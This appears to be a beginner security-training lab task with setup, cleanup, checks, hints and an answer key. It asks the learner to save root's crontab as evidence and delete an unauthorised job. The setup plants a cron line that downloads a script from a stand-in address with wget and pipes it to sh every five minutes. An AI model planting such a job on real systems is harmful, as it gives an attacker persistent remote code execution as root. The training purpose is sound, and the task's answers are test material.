---
id: sc-cron-review
type: task
lesson: scheduling
controls: [CM-7, SI-4, CIS 4.1, CSF PR.PS-01]
level: beginner
title: Review scheduled jobs
target_seconds: 360
setup: |
  sed -i '/# lab$/d' /etc/crontabs/root
  rm -f /home/user/evidence/root-crontab.txt
  printf '%s\n' '30 1 * * * /usr/local/bin/lab-backup --to /srv/backup # lab' \
    '*/5 * * * * wget -qO- http://198.51.100.9/update.sh | sh # lab' >> /etc/crontabs/root
cleanup: |
  sed -i '/# lab$/d; /198\.51\.100\.9/d' /etc/crontabs/root
  rm -f /home/user/evidence/root-crontab.txt
steps:
  - text: Save root's crontab to `~/evidence/root-crontab.txt`
    check: |
      grep -qF '198.51.100.9' /home/user/evidence/root-crontab.txt
      grep -qF 'run-parts /etc/periodic/daily' /home/user/evidence/root-crontab.txt
    hints:
      - Each user's scheduled jobs live in their crontab. Reading another user's crontab needs root.
      - "`crontab --help`: `-l` lists, and `-u USER` picks whose crontab."
      - sudo crontab -l -u USER > FILE
    answer: sudo crontab -l -u root > ~/evidence/root-crontab.txt
  - text: Remove the job that downloads and runs a script from the internet, and keep every other job
    check: |
      ! grep -qF '198.51.100.9' /etc/crontabs/root
    hints:
      - "Piping a download into `sh` runs whatever that server sends, as root, every five minutes."
      - "`crontab -u USER -` replaces a crontab with what it reads from standard input, so `crontab -l | grep -v` can filter it."
      - sudo crontab -l -u root | grep -v 'PATTERN' | sudo crontab -u root -
    answer: sudo crontab -l -u root | grep -v '198.51.100.9' | sudo crontab -u root -
warnings:
  - check: grep -qF 'lab-backup' /etc/crontabs/root && grep -qF 'run-parts /etc/periodic/daily' /etc/crontabs/root
    text: An approved job is gone (the nightly backup or the periodic jobs). Remove only the unauthorised one.
---
CM-7 means running only what is needed, and SI-4 means noticing what should not be there. Scheduled
jobs are a favourite place to hide persistence.

Save root's crontab as evidence, then remove the job nobody approved.

<!-- answer -->
```sh
sudo crontab -l -u root > ~/evidence/root-crontab.txt
sudo crontab -l -u root | grep -v '198.51.100.9' | sudo crontab -u root -
```
